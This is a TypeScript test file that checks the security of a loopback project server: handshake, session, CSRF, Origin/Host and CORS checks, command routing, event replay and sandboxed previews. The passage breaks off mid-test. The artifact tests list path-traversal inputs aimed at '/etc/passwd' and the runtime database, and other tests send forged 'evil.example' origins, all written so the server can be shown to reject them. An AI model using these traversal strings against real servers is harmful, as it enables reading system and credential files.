/**
 * Plan 10.5 — authenticated loopback project server + allowlisted command route.
 *
 * SECURITY TESTS FIRST (TDD RED): every rejection test below was written
 * before the routes existed. All tests run against a real HTTP server bound
 * to a loopback address and a real temp ProjectService database. No mocks.
 *
 * Server factory under test: ../src/project-server/server.ts
 *   createProjectServer({ databasePath, actor, artifactDir, ... })
 */

import { mkdtempSync, readdirSync, readFileSync, rmSync, statSync } from "node:fs";
import { request as httpRequest } from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import type { PlanProposalDelta } from "@engineering-runtime/runtime";
import { ArtifactStore, ProjectService } from "@engineering-runtime/runtime";
import { afterEach, describe, expect, it } from "vitest";
import { createProjectServer, type ProjectServer } from "../src/project-server/server.ts";

const tempDirs: string[] = [];
const servers: ProjectServer[] = [];

afterEach(async () => {
	for (const server of servers.splice(0)) {
		await server.close();
	}
	for (const dir of tempDirs.splice(0)) {
		rmSync(dir, { recursive: true, force: true });
	}
});

function createTempRoot(): string {
	const dir = mkdtempSync(join(tmpdir(), "project-server-10-5-"));
	tempDirs.push(dir);
	return dir;
}

interface ServerHandles {
	server: ProjectServer;
	dbPath: string;
	artifactDir: string;
	projectId: string;
	logLines: string[];
}

async function seedProject(dbPath: string, projectId: string): Promise<void> {
	const service = await ProjectService.open(dbPath);
	try {
		await service.createProject({
			commandId: `cmd-10-5-create-${projectId}`,
			expectedRevision: null,
			actor: "server-test",
			input: { id: projectId, objective: "10.5 server probe" },
		});
		await service.proposeRevision({
			commandId: `cmd-10-5-propose-${projectId}`,
			expectedRevision: 1,
			actor: "server-test",
			projectId,
			input: {
				id: `prop-${projectId}`,
				basedOnRevision: 1,
				basedOnAcceptedPlanRevision: 0,
				rationale: "10.5 server probe scope",
				proposedDelta: {
					milestones: [
						{
							id: "m-run",
							title: "Runnable milestone",
							acceptedScopeRevision: 0,
							lifecycle: "draft",
							dependencies: [],
							criteria: [
								{
									id: "c-run",
									version: 1,
									statement: "Runnable criterion holds",
									evidenceClass: "functional-check",
									requiredAt: "completion",
								},
							],
						},
					],
				},
			},
		});
		await service.acceptRevision({
			commandId: `cmd-10-5-accept-${projectId}`,
			expectedRevision: 2,
			actor: "server-test",
			projectId,
			proposalId: `prop-${projectId}`,
		});
		// startMilestone refuses empty work, so seed one linked native task.
		// Seeded revision after this link is 4; first HTTP writes use it.
		await service.linkTask({
			commandId: `cmd-10-5-link-${projectId}`,
			expectedRevision: 3,
			actor: "server-test",
			projectId,
			milestoneId: "m-run",
			taskInput: { objective: "10.5 server probe task", workspaceCwd: "/workspace" },
			declaredDependencies: [],
		});
	} finally {
		service.close();
	}
}

async function startServer(
	projectId = "srv-probe",
	options: { sessionTtlMs?: number; handshakeTtlMs?: number } = {},
): Promise<ServerHandles> {
	const root = createTempRoot();
	const dbPath = join(root, "runtime.sqlite");
	const artifactDir = join(root, "artifacts");
	await seedProject(dbPath, projectId);
	const logLines: string[] = [];
	const server = await createProjectServer({
		databasePath: dbPath,
		actor: "server-test-owner",
		artifactDir,
		sessionTtlMs: options.sessionTtlMs,
		handshakeTtlMs: options.handshakeTtlMs,
		onLog: (line) => {
			logLines.push(line);
		},
	});
	servers.push(server);
	return { server, dbPath, artifactDir, projectId, logLines };
}

interface RawResponse {
	status: number;
	headers: Record<string, string | string[] | undefined>;
	body: string;
}

/** Raw HTTP client so Host/Origin/Cookie headers stay fully under test control. */
function rawRequest(
	handles: ServerHandles,
	method: string,
	path: string,
	options: {
		headers?: Record<string, string>;
		body?: unknown;
		cookie?: string;
	} = {},
): Promise<RawResponse> {
	const headers: Record<string, string> = { ...(options.headers ?? {}) };
	let payload: string | undefined;
	if (options.body !== undefined) {
		payload = typeof options.body === "string" ? options.body : JSON.stringify(options.body);
		headers["content-type"] = "application/json";
		headers["content-length"] = String(Buffer.byteLength(payload));
	}
	if (options.cookie !== undefined) {
		headers.cookie = options.cookie;
	}
	return new Promise((resolve, reject) => {
		const req = httpRequest(
			{
				host: "127.0.0.1",
				port: handles.server.port,
				method,
				path,
				headers,
			},
			(res) => {
				const chunks: Buffer[] = [];
				res.on("data", (chunk) => chunks.push(chunk as Buffer));
				res.on("end", () => {
					resolve({
						status: res.statusCode ?? 0,
						headers: res.headers as Record<string, string | string[] | undefined>,
						body: Buffer.concat(chunks).toString("utf8"),
					});
				});
			},
		);
		req.on("error", reject);
		if (payload !== undefined) req.write(payload);
		req.end();
	});
}

interface AuthedClient {
	cookie: string;
	csrfToken: string;
	origin: string;
	host: string;
}

async function handshake(handles: ServerHandles, code?: string): Promise<AuthedClient> {
	const res = await rawRequest(handles, "POST", "/api/handshake", {
		headers: { host: handles.server.hostPort, origin: handles.server.origin },
		body: { code: code ?? handles.server.handshakeCode },
	});
	expect(res.status).toBe(200);
	const setCookie = res.headers["set-cookie"];
	const cookieLine = Array.isArray(setCookie) ? setCookie[0] : (setCookie ?? "");
	expect(cookieLine).toMatch(/HttpOnly/i);
	expect(cookieLine).toMatch(/SameSite=Strict/i);
	const cookie = cookieLine.split(";")[0] ?? "";
	expect(cookie).toMatch(/.+=.+/);
	const parsed = JSON.parse(res.body) as { csrfToken: string };
	expect(typeof parsed.csrfToken).toBe("string");
	return {
		cookie,
		csrfToken: parsed.csrfToken,
		origin: handles.server.origin,
		host: handles.server.hostPort,
	};
}

/** Authenticated same-origin write through the allowlisted command route. */
function authedCommand(
	handles: ServerHandles,
	client: AuthedClient,
	projectId: string,
	envelope: Record<string, unknown>,
	overrides: { origin?: string; host?: string; csrfToken?: string; cookie?: string } = {},
): Promise<RawResponse> {
	const headers: Record<string, string> = {
		host: overrides.host ?? client.host,
		origin: overrides.origin ?? client.origin,
	};
	if (overrides.csrfToken !== undefined) {
		if (overrides.csrfToken !== "") headers["x-csrf-token"] = overrides.csrfToken;
	} else {
		headers["x-csrf-token"] = client.csrfToken;
	}
	return rawRequest(handles, "POST", `/api/projects/${projectId}/commands`, {
		headers,
		body: envelope,
		cookie: overrides.cookie ?? client.cookie,
	});
}

async function readEvents(
	handles: ServerHandles,
	client: AuthedClient,
	since: number,
): Promise<{ events: Array<{ sequence: number }>; currentSequence: number; currentRevision: number }> {
	const res = await rawRequest(handles, "GET", `/api/projects/${handles.projectId}/events?since=${since}`, {
		headers: { host: client.host, origin: client.origin },
		cookie: client.cookie,
	});
	expect(res.status).toBe(200);
	return JSON.parse(res.body) as {
		events: Array<{ sequence: number }>;
		currentSequence: number;
		currentRevision: number;
	};
}

describe("project loopback server: bind + handshake (10.5)", () => {
	it("binds ONLY to an explicit loopback address with no remote surface", async () => {
		const handles = await startServer();
		expect(["127.0.0.1", "::1", "::ffff:127.0.0.1"]).toContain(handles.server.host);
		expect(handles.server.origin).toMatch(/^http:\/\/(127\.0\.0\.1|\[::1\]):\d+$/);
	});

	it("rejects a one-time handshake code on second use", async () => {
		const handles = await startServer();
		const first = await rawRequest(handles, "POST", "/api/handshake", {
			headers: { host: handles.server.hostPort, origin: handles.server.origin },
			body: { code: handles.server.handshakeCode },
		});
		expect(first.status).toBe(200);
		const second = await rawRequest(handles, "POST", "/api/handshake", {
			headers: { host: handles.server.hostPort, origin: handles.server.origin },
			body: { code: handles.server.handshakeCode },
		});
		expect([401, 410]).toContain(second.status);
	});

	it("rejects a wrong handshake code and an expired handshake window", async () => {
		const handles = await startServer("srv-probe", { handshakeTtlMs: 30 });
		const wrong = await rawRequest(handles, "POST", "/api/handshake", {
			headers: { host: handles.server.hostPort, origin: handles.server.origin },
			body: { code: "not-the-code" },
		});
		expect(wrong.status).toBe(401);
		await new Promise((resolve) => setTimeout(resolve, 60));
		const expired = await rawRequest(handles, "POST", "/api/handshake", {
			headers: { host: handles.server.hostPort, origin: handles.server.origin },
			body: { code: handles.server.handshakeCode },
		});
		expect([401, 410]).toContain(expired.status);
	});

	it("never accepts the handshake code in a URL", async () => {
		const handles = await startServer();
		const res = await rawRequest(
			handles,
			"GET",
			`/api/handshake?code=${encodeURIComponent(handles.server.handshakeCode)}`,
			{ headers: { host: handles.server.hostPort, origin: handles.server.origin } },
		);
		expect(res.status).toBe(404);
		// The code was not consumed by the rejected GET: a body handshake still works once.
		const client = await handshake(handles);
		expect(client.cookie).toMatch(/.+=.+/);
	});
});

describe("project loopback server: write-gate rejections (10.5)", () => {
	it("rejects unauthenticated writes before any session exists", async () => {
		const handles = await startServer();
		const res = await rawRequest(handles, "POST", `/api/projects/${handles.projectId}/commands`, {
			headers: {
				host: handles.server.hostPort,
				origin: handles.server.origin,
				"x-csrf-token": "anything",
			},
			body: { commandId: "cmd-unauth", expectedRevision: 3, kind: "run", input: {} },
		});
		expect(res.status).toBe(401);
	});

	it("rejects writes with a missing session, and reads too", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		const badCookie = await authedCommand(
			handles,
			client,
			handles.projectId,
			{ commandId: "cmd-bad-cookie", expectedRevision: 3, kind: "run", input: {} },
			{ cookie: "wb_session=nope" },
		);
		expect(badCookie.status).toBe(401);
		const read = await rawRequest(handles, "GET", `/api/projects/${handles.projectId}/view`, {
			headers: { host: handles.server.hostPort },
		});
		expect(read.status).toBe(401);
	});

	it("rejects writes after session expiry", async () => {
		const handles = await startServer("srv-probe", { sessionTtlMs: 30 });
		const client = await handshake(handles);
		await new Promise((resolve) => setTimeout(resolve, 60));
		const res = await authedCommand(handles, client, handles.projectId, {
			commandId: "cmd-expired",
			expectedRevision: 3,
			kind: "run",
			input: {},
		});
		expect(res.status).toBe(401);
	});

	it("rejects writes with the wrong Origin and the wrong Host", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		const envelope = { commandId: "cmd-origin", expectedRevision: 3, kind: "run", input: {} };
		const evilOrigin = await authedCommand(handles, client, handles.projectId, envelope, {
			origin: "http://evil.example",
		});
		expect(evilOrigin.status).toBe(403);
		const nullOrigin = await authedCommand(handles, client, handles.projectId, envelope, {
			origin: "null",
		});
		expect(nullOrigin.status).toBe(403);
		const missingOrigin = await rawRequest(handles, "POST", `/api/projects/${handles.projectId}/commands`, {
			headers: { host: client.host, "x-csrf-token": client.csrfToken },
			body: envelope,
			cookie: client.cookie,
		});
		expect(missingOrigin.status).toBe(403);
		const wrongHost = await authedCommand(handles, client, handles.projectId, envelope, {
			host: "evil.example",
		});
		expect(wrongHost.status).toBe(403);
	});

	it("rejects writes with missing or wrong CSRF tokens", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		const envelope = { commandId: "cmd-csrf", expectedRevision: 3, kind: "run", input: {} };
		const missing = await authedCommand(handles, client, handles.projectId, envelope, { csrfToken: "" });
		expect(missing.status).toBe(403);
		const wrong = await authedCommand(handles, client, handles.projectId, envelope, {
			csrfToken: "0".repeat(64),
		});
		expect(wrong.status).toBe(403);
	});

	it("uses restrictive CORS: no wildcard, no foreign origin reflection", async () => {
		const handles = await startServer();
		const preflight = await rawRequest(handles, "OPTIONS", `/api/projects/${handles.projectId}/commands`, {
			headers: {
				host: handles.server.hostPort,
				origin: "http://evil.example",
				"access-control-request-method": "POST",
			},
		});
		expect(preflight.headers["access-control-allow-origin"]).not.toBe("*");
		expect(preflight.headers["access-control-allow-origin"]).not.toBe("http://evil.example");
	});
});

describe("project loopback server: six mutating interactions (10.5)", () => {
	async function _runMilestone(
		handles: ServerHandles,
		client: AuthedClient,
		commandId: string,
	): Promise<{ runId: string; revision: number }> {
		const res = await authedCommand(handles, client, handles.projectId, {
			commandId,
			expectedRevision: 4,
			kind: "run",
			input: { milestoneId: "m-run" },
		});
		expect(res.status).toBe(200);
		const parsed = JSON.parse(res.body) as { revision: number; eventIds: string[]; result: { id: string } };
		expect(parsed.eventIds.length).toBeGreaterThan(0);
		return { runId: parsed.result.id, revision: parsed.revision };
	}

	it("accept/run/pause/resume/cancel flow through the same envelope, validation, policy, and CAS as CLI", async () => {
		const root = createTempRoot();
		const dbPath = join(root, "runtime.sqlite");
		const service = await ProjectService.open(dbPath);
		const projectId = "flow-probe";
		try {
			await service.createProject({
				commandId: "cmd-flow-create",
				expectedRevision: null,
				actor: "server-test",
				input: { id: projectId, objective: "10.5 flow probe" },
			});
			await service.proposeRevision({
				commandId: "cmd-flow-propose",
				expectedRevision: 1,
				actor: "server-test",
				projectId,
				input: {
					id: "prop-flow",
					basedOnRevision: 1,
					basedOnAcceptedPlanRevision: 0,
					rationale: "flow scope",
					proposedDelta: {
						milestones: [
							{
								id: "m-flow",
								title: "Flow milestone",
								acceptedScopeRevision: 0,
								lifecycle: "draft",
								dependencies: [],
								criteria: [
									{
										id: "c-flow",
										version: 1,
										statement: "Flow criterion holds",
										evidenceClass: "functional-check",
										requiredAt: "completion",
									},
								],
							},
						],
					},
				},
			});
		} finally {
			service.close();
		}
		const logLines: string[] = [];
		const server = await createProjectServer({
			databasePath: dbPath,
			actor: "server-test-owner",
			artifactDir: join(root, "artifacts"),
			onLog: (line) => {
				logLines.push(line);
			},
		});
		servers.push(server);
		const handles: ServerHandles = { server, dbPath, artifactDir: join(root, "artifacts"), projectId, logLines };
		const client = await handshake(handles);

		const accept = await authedCommand(handles, client, projectId, {
			commandId: "cmd-flow-accept",
			expectedRevision: 2,
			kind: "accept",
			input: { proposalId: "prop-flow" },
		});
		expect(accept.status).toBe(200);
		const acceptParsed = JSON.parse(accept.body) as { revision: number };
		expect(acceptParsed.revision).toBe(3);

		// startMilestone refuses empty work: link one native task directly
		// (link is setup, not one of the six HTTP interactions under test).
		const linker = await ProjectService.open(dbPath);
		let linkRevision = 3;
		try {
			const linked = await linker.linkTask({
				commandId: "cmd-flow-link",
				expectedRevision: 3,
				actor: "server-test-owner",
				projectId,
				milestoneId: "m-flow",
				taskInput: { objective: "flow probe task", workspaceCwd: "/workspace" },
				declaredDependencies: [],
			});
			linkRevision = linked.revision;
		} finally {
			linker.close();
		}

		const started = await authedCommand(handles, client, projectId, {
			commandId: "cmd-flow-run",
			expectedRevision: linkRevision,
			kind: "run",
			input: { milestoneId: "m-flow" },
		});
		expect(started.status).toBe(200);
		const startedParsed = JSON.parse(started.body) as { revision: number; result: { id: string } };
		const runId = startedParsed.result.id;
		expect(typeof runId).toBe("string");

		const paused = await authedCommand(handles, client, projectId, {
			commandId: "cmd-flow-pause",
			expectedRevision: startedParsed.revision,
			kind: "pause",
			input: { runId },
		});
		expect(paused.status).toBe(200);
		const pausedParsed = JSON.parse(paused.body) as { revision: number; result: { state: string } };
		expect(pausedParsed.result.state).toBe("paused");

		const resumed = await authedCommand(handles, client, projectId, {
			commandId: "cmd-flow-resume",
			expectedRevision: pausedParsed.revision,
			kind: "resume",
			input: { runId },
		});
		expect(resumed.status).toBe(200);

		const cancelled = await authedCommand(handles, client, projectId, {
			commandId: "cmd-flow-cancel",
			expectedRevision: (JSON.parse(resumed.body) as { revision: number }).revision,
			kind: "cancel",
			input: { runId, reason: "probe complete" },
		});
		expect(cancelled.status).toBe(200);
		expect((JSON.parse(cancelled.body) as { result: { state: string } }).result.state).toBe("cancelled");
	});

	it("records approve and deny decisions as durable approvals with identical envelopes", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		const approve = await authedCommand(handles, client, handles.projectId, {
			commandId: "cmd-approve-1",
			expectedRevision: 4,
			kind: "approve",
			input: {
				operationDigest: "sha256:probe-operation",
				planRevision: 1,
				operations: ["run-checks"],
				reason: "probe approval",
			},
		});
		expect(approve.status).toBe(200);
		const approveParsed = JSON.parse(approve.body) as { revision: number };
		const deny = await authedCommand(handles, client, handles.projectId, {
			commandId: "cmd-deny-1",
			expectedRevision: approveParsed.revision,
			kind: "deny",
			input: {
				operationDigest: "sha256:probe-denied-operation",
				planRevision: 1,
				operations: ["run-checks"],
				reason: "probe denial",
			},
		});
		expect(deny.status).toBe(200);
		const checker = await ProjectService.open(handles.dbPath);
		try {
			const approvals = await checker.listApprovals(handles.projectId);
			const byDigest = new Map(approvals.map((entry) => [entry.operationDigest, entry]));
			expect(byDigest.get("sha256:probe-operation")?.approved).toBe(true);
			expect(byDigest.get("sha256:probe-denied-operation")?.approved).toBe(false);
		} finally {
			checker.close();
		}
	});

	it("reuses a command ID on double-click/reconnect with byte-identical acknowledgement", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		const envelope = {
			commandId: "cmd-double-click",
			expectedRevision: 4,
			kind: "run",
			input: { milestoneId: "m-run" },
		};
		const first = await authedCommand(handles, client, handles.projectId, envelope);
		expect(first.status).toBe(200);
		const eventsBefore = await readEvents(handles, client, 0);
		const second = await authedCommand(handles, client, handles.projectId, envelope);
		expect(second.status).toBe(200);
		expect(second.body).toBe(first.body);
		const eventsAfter = await readEvents(handles, client, 0);
		expect(eventsAfter.currentSequence).toBe(eventsBefore.currentSequence);
	});

	it("rejects a changed payload that tries to reuse a consenting command ID", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		const first = await authedCommand(handles, client, handles.projectId, {
			commandId: "cmd-consent",
			expectedRevision: 4,
			kind: "run",
			input: { milestoneId: "m-run" },
		});
		expect(first.status).toBe(200);
		const committedRevision = (JSON.parse(first.body) as { revision: number }).revision;
		const reuse = await authedCommand(handles, client, handles.projectId, {
			commandId: "cmd-consent",
			expectedRevision: committedRevision,
			kind: "run",
			input: { milestoneId: "m-run", candidateBase: "different-base" },
		});
		expect(reuse.status).toBe(409);
	});

	it("refuses stale acceptance: wrong CAS revision and superseded proposal base", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		const wrongCas = await authedCommand(handles, client, handles.projectId, {
			commandId: "cmd-stale-cas",
			expectedRevision: 999,
			kind: "accept",
			input: { proposalId: "prop-srv-probe" },
		});
		expect(wrongCas.status).toBe(409);
		expect(wrongCas.body).toMatch(/revision/i);
	});

	it("refuses SUPERSEDED-base acceptance with recovery guidance (correct CAS, older accepted base)", async () => {
		const root = createTempRoot();
		const dbPath = join(root, "runtime.sqlite");
		const projectId = "superseded-probe";
		const milestoneDelta = (id: string): PlanProposalDelta => ({
			milestones: [
				{
					id,
					title: `Milestone ${id}`,
					acceptedScopeRevision: 0,
					lifecycle: "draft",
					dependencies: [],
					criteria: [
						{
							id: `c-${id}`,
							version: 1,
							statement: `Criterion holds for ${id}`,
							evidenceClass: "functional-check",
							requiredAt: "completion",
						},
					],
				},
			],
		});
		const setup = await ProjectService.open(dbPath);
		try {
			await setup.createProject({
				commandId: "cmd-sup-create",
				expectedRevision: null,
				actor: "server-test",
				input: { id: projectId, objective: "10.5 superseded-base probe" },
			});
			await setup.proposeRevision({
				commandId: "cmd-sup-propose-old",
				expectedRevision: 1,
				actor: "server-test",
				projectId,
				input: {
					id: "prop-old",
					basedOnRevision: 1,
					basedOnAcceptedPlanRevision: 0,
					rationale: "older proposal, never rebased",
					proposedDelta: milestoneDelta("m-old"),
				},
			});
			await setup.proposeRevision({
				commandId: "cmd-sup-propose-a",
				expectedRevision: 2,
				actor: "server-test",
				projectId,
				input: {
					id: "prop-a",
					basedOnRevision: 2,
					basedOnAcceptedPlanRevision: 0,
					rationale: "first accepted scope",
					proposedDelta: milestoneDelta("m-a"),
				},
			});
		} finally {
			setup.close();
		}
		const logLines: string[] = [];
		const server = await createProjectServer({
			databasePath: dbPath,
			actor: "server-test-owner",
			artifactDir: join(root, "artifacts"),
			onLog: (line) => {
				logLines.push(line);
			},
		});
		servers.push(server);
		const handles: ServerHandles = { server, dbPath, artifactDir: join(root, "artifacts"), projectId, logLines };
		const client = await handshake(handles);

		const acceptA = await authedCommand(handles, client, projectId, {
			commandId: "cmd-sup-accept-a",
			expectedRevision: 3,
			kind: "accept",
			input: { proposalId: "prop-a" },
		});
		expect(acceptA.status).toBe(200);
		const revAfterA = (JSON.parse(acceptA.body) as { revision: number }).revision;

		const proposer = await ProjectService.open(dbPath);
		try {
			await proposer.proposeRevision({
				commandId: "cmd-sup-propose-b",
				expectedRevision: revAfterA,
				actor: "server-test-owner",
				projectId,
				input: {
					id: "prop-b",
					basedOnRevision: revAfterA,
					basedOnAcceptedPlanRevision: 1,
					rationale: "second accepted scope",
					proposedDelta: milestoneDelta("m-b"),
				},
			});
		} finally {
			proposer.close();
		}
		const viewAfterPropose = await rawRequest(handles, "GET", `/api/projects/${projectId}/view`, {
			headers: { host: client.host },
			cookie: client.cookie,
		});
		expect(viewAfterPropose.status).toBe(200);
		const revBeforeAcceptB = (JSON.parse(viewAfterPropose.body) as { revision: number }).revision;

		const acceptB = await authedCommand(handles, client, projectId, {
			commandId: "cmd-sup-accept-b",
			expectedRevision: revBeforeAcceptB,
			kind: "accept",
			input: { proposalId: "prop-b" },
		});
		expect(acceptB.status).toBe(200);
		const revAfterB = (JSON.parse(acceptB.body) as { revision: number }).revision;

		// Correct CAS, but prop-old's base predates the accepted plan revision:
		// must be refused with recovery guidance, not silently applied.
		const stale = await authedCommand(handles, client, projectId, {
			commandId: "cmd-sup-accept-old",
			expectedRevision: revAfterB,
			kind: "accept",
			input: { proposalId: "prop-old" },
		});
		expect(stale.status).toBe(409);
		expect(stale.body).toMatch(/stale/i);
		expect(stale.body).toMatch(/recovery|rebase/i);
	});

	it("rejects unknown command kinds and malformed envelopes", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		const unknown = await authedCommand(handles, client, handles.projectId, {
			commandId: "cmd-unknown",
			expectedRevision: 3,
			kind: "publish",
			input: {},
		});
		expect(unknown.status).toBe(400);
		const missingId = await authedCommand(handles, client, handles.projectId, {
			expectedRevision: 3,
			kind: "run",
			input: { milestoneId: "m-run" },
		});
		expect(missingId.status).toBe(400);
		const missingKind = await authedCommand(handles, client, handles.projectId, {
			commandId: "cmd-no-kind",
			expectedRevision: 3,
			input: {},
		});
		expect(missingKind.status).toBe(400);
	});

	it("shows results only after authoritative acknowledgement", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		const viewBefore = await rawRequest(handles, "GET", `/api/projects/${handles.projectId}/view`, {
			headers: { host: client.host },
			cookie: client.cookie,
		});
		expect(viewBefore.status).toBe(200);
		const revisionBefore = (JSON.parse(viewBefore.body) as { revision: number }).revision;
		const started = await authedCommand(handles, client, handles.projectId, {
			commandId: "cmd-ack-run",
			expectedRevision: revisionBefore,
			kind: "run",
			input: { milestoneId: "m-run" },
		});
		expect(started.status).toBe(200);
		const ack = JSON.parse(started.body) as { revision: number; eventIds: string[]; result: { id: string } };
		expect(ack.eventIds.length).toBeGreaterThan(0);
		const viewAfter = await rawRequest(handles, "GET", `/api/projects/${handles.projectId}/view`, {
			headers: { host: client.host },
			cookie: client.cookie,
		});
		expect((JSON.parse(viewAfter.body) as { revision: number }).revision).toBe(ack.revision);
		expect((JSON.parse(viewAfter.body) as { revision: number }).revision).toBeGreaterThan(revisionBefore);
	});
});

describe("project loopback server: reads, cursors, recovery (10.5)", () => {
	it("serves read projections with revision/cursor support and bounded polling", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		const view = await rawRequest(handles, "GET", `/api/projects/${handles.projectId}/view`, {
			headers: { host: client.host },
			cookie: client.cookie,
		});
		expect(view.status).toBe(200);
		const parsed = JSON.parse(view.body) as {
			projectId: string;
			revision: number;
			lastSequence: number;
			overview: unknown;
			plan: unknown;
			work: unknown;
			evidence: unknown;
		};
		expect(parsed.projectId).toBe(handles.projectId);
		expect(parsed.overview).toBeDefined();
		expect(parsed.plan).toBeDefined();
		expect(parsed.work).toBeDefined();
		expect(parsed.evidence).toBeDefined();
		const page = await rawRequest(handles, "GET", `/api/projects/${handles.projectId}/events?since=0&limit=1`, {
			headers: { host: client.host },
			cookie: client.cookie,
		});
		expect(page.status).toBe(200);
		const pageParsed = JSON.parse(page.body) as {
			events: unknown[];
			currentSequence: number;
			currentRevision: number;
			truncated: boolean;
		};
		expect(pageParsed.events).toHaveLength(1);
		expect(pageParsed.truncated).toBe(true);
		expect(pageParsed.currentRevision).toBe(parsed.revision);
	});

	it("recovers across disconnects: a stale cursor replays missed events, an invalid cursor resnapshots", async () => {
		const root = createTempRoot();
		const dbPath = join(root, "runtime.sqlite");
		await seedProject(dbPath, "reconnect-probe");
		const logLines: string[] = [];
		const first = await createProjectServer({
			databasePath: dbPath,
			actor: "server-test-owner",
			artifactDir: join(root, "artifacts"),
			onLog: (line) => {
				logLines.push(line);
			},
		});
		servers.push(first);
		let handles: ServerHandles = {
			server: first,
			dbPath,
			artifactDir: join(root, "artifacts"),
			projectId: "reconnect-probe",
			logLines,
		};
		const client = await handshake(handles);
		const baseline = await readEvents(handles, client, 0);
		const cursor = baseline.currentSequence;
		// Disconnect: shut the listener down while "work" happens via the service path.
		await first.close();
		servers.splice(servers.indexOf(first), 1);
		const worker = await ProjectService.open(dbPath);
		let runId = "";
		try {
			const started = await worker.startMilestone({
				commandId: "cmd-reconnect-run",
				expectedRevision: 4,
				actor: "server-test-owner",
				projectId: "reconnect-probe",
				milestoneId: "m-run",
			});
			runId = started.result.id;
		} finally {
			worker.close();
		}
		expect(runId).not.toBe("");
		// Reconnect: a fresh listener over the same database replays from the stale cursor.
		const second = await createProjectServer({
			databasePath: dbPath,
			actor: "server-test-owner",
			artifactDir: join(root, "artifacts"),
			onLog: (line) => {
				logLines.push(line);
			},
		});
		servers.push(second);
		handles = { ...handles, server: second };
		const reconnected = await handshake(handles);
		const replay = await readEvents(handles, reconnected, cursor);
		expect(replay.events.length).toBeGreaterThan(0);
		expect(replay.events[0]?.sequence).toBe(cursor + 1);
		expect(JSON.stringify(replay.events)).toContain(runId);
		// An invalid cursor cannot silently fast-forward: the server demands a resnapshot.
		const invalid = await rawRequest(handles, "GET", `/api/projects/${handles.projectId}/events?since=-5`, {
			headers: { host: reconnected.host },
			cookie: reconnected.cookie,
		});
		expect(invalid.status).toBe(200);
		expect((JSON.parse(invalid.body) as { resnapshot: boolean }).resnapshot).toBe(true);
	});
});

describe("project loopback server: artifacts, previews, injection (10.5)", () => {
	it("reads artifacts by authorized ID only and rejects arbitrary filesystem paths", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		const store = new ArtifactStore(handles.artifactDir);
		const stored = store.putText("probe log line one\nprobe log line two\n", "text/plain; charset=utf-8");
		const ok = await rawRequest(handles, "GET", `/api/projects/${handles.projectId}/artifacts/${stored.sha256}`, {
			headers: { host: client.host },
			cookie: client.cookie,
		});
		expect(ok.status).toBe(200);
		expect(ok.body).toContain("probe log line one");
		for (const hostile of [
			"../../../../etc/passwd",
			"..%2f..%2fetc%2fpasswd",
			"..%252f..%252fetc%252fpasswd",
			"not-a-hash",
			"sha256:zzzz",
			`${stored.sha256}/../../runtime.sqlite`,
		]) {
			const res = await rawRequest(handles, "GET", `/api/projects/${handles.projectId}/artifacts/${hostile}`, {
				headers: { host: client.host },
				cookie: client.cookie,
			});
			expect([400, 404]).toContain(res.status);
		}
		const missing = await rawRequest(
			handles,
			"GET",
			`/api/projects/${handles.projectId}/artifacts/${"0".repeat(64)}`,
			{ headers: { host: client.host }, cookie: client.cookie },
		);
		expect(missing.status).toBe(404);
	});

	it("serves untrusted previews sandboxed on a separate-origin-equivalent that cannot invoke commands", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		const preview = await rawRequest(
			handles,
			"GET",
			`/api/projects/${handles.projectId}/preview?type=log&ref=${"a".repeat(64)}`,
			{ headers: { host: client.host }, cookie: client.cookie },
		);
		expect(preview.status).toBe(200);
		const csp = preview.headers["content-security-policy"] ?? "";
		expect(String(csp)).toMatch(/sandbox/);
		expect(String(csp)).not.toMatch(/allow-same-origin/);
		// A sandboxed (opaque-origin) fetch presents `Origin: null`: the command route refuses it.
		const nullOriginWrite = await authedCommand(
			handles,
			client,
			handles.projectId,
			{ commandId: "cmd-preview-escape", expectedRevision: 3, kind: "run", input: {} },
			{ origin: "null" },
		);
		expect(nullOriginWrite.status).toBe(403);
	});

	it("serves previews from a SECOND loopback listener that cannot invoke command routes", async () => {
		const handles = await startServer();
		const client = await handshake(handles);
		// The second listener is a separate origin: same loopback host, different port.
		expect(handles.server.previewOrigin).toBeDefined();
		expect(handles.server.previewOrigin).not.toBe(handles.server.origin);
		const mainPort = handles.server.port;
		const previewPort = handles.server.previewPort;
		expect(previewPort).toBeGreaterThan(0);
		expect(previewPort).not.toBe(mainPort);
		expect(["127.0.0.1", "::1", "::ffff:127.0.0.1"]).toContain(
			handles.server.previewOrigin.match(/^http:\/\/(\[::1\]|127\.0\.0\.1)/)?.[1] === "[::1]" ? "::1" : "127.0.0.1",
		);

		const store = new ArtifactStore(handles.artifactDir);
		const stored = store.putText("preview origin probe <b>bold</b>\n", "text/plain; charset=utf-8");
		const previewUrl = new URL(`/preview?ref=${stored.sha256}`, handles.server.previewOrigin);
		const previewRes = await new Promise<RawResponse>((resolve, reject) => {
			const req = httpRequest(
				{
					host: "127.0.0.1",
					port: previewPort,
					method: "GET",
					path: `${previewUrl.pathname}${previewUrl.search}`,
					headers: {
						host: `127.0.0.1:${previewPort}`,
						// Even when the browser sends the owner's cookie, the
						// preview listener must not honor any session.
						cookie: client.cookie,
						origin: handles.server.origin,
					},
				},
				(res) => {
					const chunks: Buffer[] = [];
					res.on("data", (chunk) => chunks.push(chunk as Buffer));
					res.on("end", () =>
						resolve({
							status: res.statusCode ?? 0,
							headers: res.headers as Record<string, string | string[] | undefined>,
							body: Buffer.concat(chunks).toString("utf8"),
						}),
					);
				},
			);
			req.on("error", reject);
			req.end();
		});
		expect(previewRes.status).toBe(200);
		expect(String(previewRes.headers["content-type"] ?? "")).toMatch(/text\/html/);
		expect(String(previewRes.headers["content-security-policy"] ?? "")).toMatch(/sandbox/);
		expect(String(previewRes.headers["content-security-policy"] ?? "")).not.toMatch(/allow-same-origin/);
		// No session machinery on the preview origin: never sets cookies.
		expect(previewRes.headers["set-cookie"]).toBeUndefined();
		// Attack markup is escaped text even here.
		expect(previewRes.body).not.toContain("<b>");
